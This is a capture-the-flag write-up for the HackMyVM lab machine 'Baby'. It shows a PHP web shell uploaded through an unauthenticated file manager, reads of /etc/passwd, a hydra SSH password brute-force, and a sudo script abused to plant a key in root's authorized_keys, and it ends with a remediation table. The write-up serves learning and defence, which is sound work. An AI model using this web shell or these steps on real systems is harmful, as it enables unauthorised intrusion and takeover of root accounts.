# Baby Write-up

| Field | Value |
| --- | --- |
| Platform | HackMyVM |
| Machine | Baby |
| Difficulty | Easy |
| Services | `22/tcp` OpenSSH 8.4p1, `80/tcp` Apache 2.4.62, PHP 8.3.19 |
| Vulnerability | Unauthenticated upload in a custom PHP file manager (CWE-306, CWE-434), no CVE |
| Date | 2026-11-30 |

Port 80 runs a PHP file manager that takes uploads with no login. That means we can drop a web shell in there and land as `www-data`. In `/etc/passwd`, the GECOS field of user `aaa` gives away the shared password: `root`. The same password works for `aaa`, `bbb`, and `ccc`. User `ccc` can run `/opt/ccc.sh` as root without a password, and that script copies a public key we control into root's `authorized_keys`. After that, root is one SSH command away.

There is no CVE for this box. The file manager is custom, so the weaknesses are the missing login, the missing upload check, and the password hint sitting in `/etc/passwd`.

```mermaid
flowchart LR
    A["80/tcp<br/>Simple PHP File Manager"] -->|"upload webshell.php"| B["www-data"]
    B -->|"GECOS in /etc/passwd"| C["aaa / bbb / ccc<br/>password: root"]
    C -->|"sudo /opt/ccc.sh"| D["root's authorized_keys"]
    D -->|"ssh -i id_rsa root"| E["root"]
```

## 1. Recon

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ nmap -sC -sV 192.168.1.12
Starting Nmap 7.98 ( https://nmap.org ) at 2026-11-30 15:58 +0700
Nmap scan report for 192.168.1.12
Host is up (0.0056s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey: 
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Only ports 22 and 80 are open. SSH needs credentials we do not have yet, so the web app is the way in. The `_sfm_xsrf` cookie tells us what the app is:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -sI http://192.168.1.12/
HTTP/1.1 200 OK
Server: Apache/2.4.62 (Debian)
Set-Cookie: _sfm_xsrf=823ac2272c505dafcc6a857c4a8f7a2f
Content-Type: text/html; charset=UTF-8
```

`-sI` makes curl send a HEAD request, so only the headers come back. `_sfm_xsrf` is the anti-CSRF token of Simple PHP File Manager (John Campbell, MIT). The page opens with no login.

<img src="ui-web.png" alt="Simple PHP File Manager page at 192.168.1.12" width="100%">

## 2. Web shell as www-data

The manager accepts a PHP file, and Apache executes it. The upload form posts `do=upload` and puts the file in `file_data`, while the page itself carries the XSRF token. That makes a browser upload enough for this step. Save the following as `webshell.php`:

```php
<?php
if(isset($_GET['cmd'])){
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
}
?>
```

Upload it through the form (the page sends the XSRF token for you), then run commands through the `cmd` parameter:

<img src="uploaded-shell.png" alt="File manager listing webshell.php after upload" width="100%">

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s "http://192.168.1.12/webshell.php?cmd=id"
<pre>uid=33(www-data) gid=33(www-data) groups=33(www-data)
</pre>
```

That means one command per request. To save typing, I use this helper:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ r() { curl -s -G "http://192.168.1.12/webshell.php" --data-urlencode "cmd=$1"; }
```

Every reply comes wrapped in `<pre>`, so from here on I leave the wrapper out.

Why did the upload work? The handler in `index.php` (read through the shell) trusts both the folder and the file name coming from the browser:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ r 'sed -n "76,81p" /var/www/html/index.php'
} elseif ($_POST['do'] == 'upload') {
	var_dump($_POST);
	var_dump($_FILES);
	var_dump($_FILES['file_data']['tmp_name']);
	var_dump(move_uploaded_file($_FILES['file_data']['tmp_name'], $file.'/'.$_FILES['file_data']['name']));
	exit;
}
```

## 3. Hint in /etc/passwd

`/etc/passwd`:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ r 'cat /etc/passwd'
root:x:0:0:root:/root:/bin/bash
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
welcome:x:1000:1000:,,,:/home/welcome:/bin/bash
aaa:x:1001:1001:pa**wd -> root:/home/aaa:/bin/bash
bbb:x:1002:1002:,,,:/home/bbb:/bin/bash
ccc:x:1003:1003:,,,:/home/ccc:/bin/bash
```

GECOS is the free-form fifth field. In `aaa` it holds `pa**wd -> root`, which reads as the password `root`. All three users run `/bin/bash`, so any of them can log in over SSH.

<img src="passwd-hint.png" alt="Web shell reply showing /etc/passwd with the aaa hint" width="100%">

Before leaving the shell, check the local paths that usually lead to root: sudo rights, SUID binaries, writable files, and anything root runs on a timer. The first three are dead here. `sudo` cannot even ask for a password without a terminal, the SUID programs are just the ones Debian ships with, and `www-data` can only write two files, both in the web folder.

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ r 'sudo -l 2>&1'
sudo: a terminal is required to read the password; either use the -S option to read from standard input or configure an askpass helper
sudo: a password is required

┌──(nothspec㉿Nothspec)-[~]
└─$ r 'find / -perm -4000 -type f 2>/dev/null'
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/su
/usr/bin/umount
/usr/bin/pkexec
/usr/bin/sudo
/usr/bin/passwd
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/libexec/polkit-agent-helper-1

┌──(nothspec㉿Nothspec)-[~]
└─$ r 'find / -writable -type f 2>/dev/null | grep -v -E "^/(proc|sys|dev)"'
/var/www/html/webshell.php
/var/www/html/index.php
```

The `grep -v` drops `/proc`, `/sys`, and `/dev`, because those mounts are writable by design and only add noise. Nothing outside the web folder is writable, so the next question is what root leaves exposed on purpose. Two findings point at the next step:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ r 'ls -la /opt'
-rwx------ 1 root root 69 Oct 12  2025 ccc.sh

┌──(nothspec㉿Nothspec)-[~]
└─$ r 'grep -E "^PermitRootLogin" /etc/ssh/sshd_config'
PermitRootLogin yes
```

A 69-byte script owned by root and named after `ccc`, plus root allowed to log in over SSH. So the order is: grab the password first (step 4), then use the `ccc` account.

---

## 4. Finding the password from the hint

`pa**wd -> root` reads as "the password is `root`". Since the three users were created together, one password list covers all of them:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ cat users.txt
aaa
bbb
ccc

┌──(nothspec㉿Nothspec)-[~]
└─$ cat passwords.txt
root
baby
password
password1
passw0rd
P@ssw0rd
123456
qwerty
admin
letmein
welcome
...
```

Then throw the credentials at SSH:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ hydra -L users.txt -P passwords.txt -t 16 -I ssh://192.168.1.12
Hydra v9.6 (c) 2023 by van Hauser/THC & David Maciejak
[DATA] attacking ssh://192.168.1.12:22/
[22][ssh] host: 192.168.1.12   login: aaa   password: root
[22][ssh] host: 192.168.1.12   login: bbb   password: root
[22][ssh] host: 192.168.1.12   login: ccc   password: root
1 of 1 target successfully completed, 3 valid passwords found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-11-30 17:20:34
```

All three match `root`. Log in once to confirm:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ssh aaa@192.168.1.12
aaa@192.168.1.12's password:
aaa@Baby:~$ id
uid=1001(aaa) gid=1001(aaa) groups=1001(aaa)
```

Running `sudo -l` on each account lines up the rules like this.

| User | Password | sudo rights |
| --- | --- | --- |
| `aaa` | `root` | `(ALL) NOPASSWD: /usr/bin/wc` |
| `bbb` | `root` | `(ALL) NOPASSWD: /usr/bin/ls` |
| `ccc` | `root` | `(ALL) NOPASSWD: /opt/ccc.sh` |

`NOPASSWD` means sudo will not ask for a password. `wc` and `ls` do not give you a shell. The one that matters is `ccc`:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ssh ccc@192.168.1.12
ccc@192.168.1.12's password:

ccc@Baby:~$ sudo -l
Matching Defaults entries for ccc on Baby:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User ccc may run the following commands on Baby:
    (ALL) NOPASSWD: /opt/ccc.sh
```

---

## 5. From ccc to root

`ccc` cannot read `/opt/ccc.sh`, so just run it first. The error message tells us exactly what the script needs:

```bash
ccc@Baby:~$ sudo /opt/ccc.sh
cp: cannot stat '/home/ccc/.ssh/id_rsa.pub': No such file or directory
```

The script wants to copy `ccc`'s public key into a root-owned location. The file does not exist yet, so the copy fails.

Make a keypair first. The private key stays with `ccc`, and the public key is what gets copied:

```bash
ccc@Baby:~$ mkdir -p ~/.ssh
ccc@Baby:~$ ssh-keygen -t rsa -b 2048 -N "" -f ~/.ssh/id_rsa
```

`-N ""` sets an empty passphrase so the key works without a prompt, and `-f` writes the key to the path the script reads.

Run it again:

```bash
ccc@Baby:~$ sudo /opt/ccc.sh
ccc@Baby:~$ echo $?
0
```

`authorized_keys` is the list of keys allowed to log in as that user. Since the script ran as root, our key is now in root's list. Log in with the matching private key:

```bash
ccc@Baby:~$ ssh -i ~/.ssh/id_rsa root@127.0.0.1
root@Baby:~# id
uid=0(root) gid=0(root) groups=0(root)
```

Now that we are root, we can read the script. It does exactly what the error implied:

```bash
root@Baby:~# cat /opt/ccc.sh
#!/bin/bash

cp /home/ccc/.ssh/id_rsa.pub /root/.ssh/authorized_keys
```

The `ssh` command still runs as `ccc`. What changes is the new session: sshd matches our private key against the public key in `/root/.ssh/authorized_keys` and opens a shell as root. That differs from `sudo /opt/ccc.sh`, which runs one script as root and leaves the prompt at `ccc`.

Root login also works over the network, because `PermitRootLogin yes` is set.

---

## 6. Flags

```bash
root@Baby:~# cat /home/bbb/user.txt
--- Objective Secured ---

root@Baby:~# cat /root/root.txt
--- Objective Secured ---
```

| Flag | Path | Note |
| --- | --- | --- |
| User | `/home/bbb/user.txt` | `-rwx------ root root`. It sits in `bbb`'s home but belongs to root, so even `bbb` cannot read it. We can only grab it after becoming root |
| Root | `/root/root.txt` | `-rw-r--r-- root root` |

---

## 7. What went wrong, and how to fix it

| # | Finding | Impact | Fix |
| --- | --- | --- | --- |
| 1 | Simple PHP File Manager deployed with no login, a writable web folder, and no upload validation | Anyone can run commands as `www-data` | Take the manager off the server, or turn on the password block, check extension and file type, store uploads outside the web folder, and remove execute permission |
| 2 | `var_dump()` left in the upload handler | Leaks POST data and temp file paths | Remove the debug output |
| 3 | Weak shared password `root` for `aaa`, `bbb`, and `ccc`, with the hint sitting in a GECOS field | All three accounts are trivial to guess | Unique strong passwords, and no password hints in `/etc/passwd` |
| 4 | `sudo NOPASSWD` on a script that copies an attacker-controlled file into root's key list | `ccc` walks straight to root | Do not let a privileged script trust a user-owned file; use a dedicated root-owned key or drop the copy step |
| 5 | `PermitRootLogin yes` | Key-based root login from any network | `PermitRootLogin prohibit-password` (or `no`) plus a tight `AllowUsers` |
| 6 | Unused local users and extra sudo rules (`aaa`, `bbb` with `wc` and `ls`) | More surface to attack | Remove the unused accounts and sudo rules |

So the path to root comes down to four small mistakes: an upload with no login, a password hint in `/etc/passwd`, a password reused across accounts, and a sudo script that installs an attacker's key for root.
